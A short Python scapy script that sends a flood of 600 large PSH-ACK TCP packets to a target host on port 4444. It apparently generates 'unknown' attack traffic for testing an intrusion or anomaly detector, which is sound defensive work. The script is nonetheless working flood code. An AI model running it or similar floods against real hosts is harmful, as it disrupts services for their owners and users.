from scapy.all import IP, TCP, Raw, send
import random, sys

target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = 4444  # unusual port, nothing like the trained attacks
payload = "X" * 1400

print(f"Launching an UNKNOWN attack (large PSH-ACK data flood) on {target}:{port}...")
pkts = [IP(dst=target)/TCP(sport=random.randint(1024, 65535), dport=port, flags="PA")/Raw(load=payload)
        for _ in range(600)]
send(pkts, verbose=False)
print("Done.")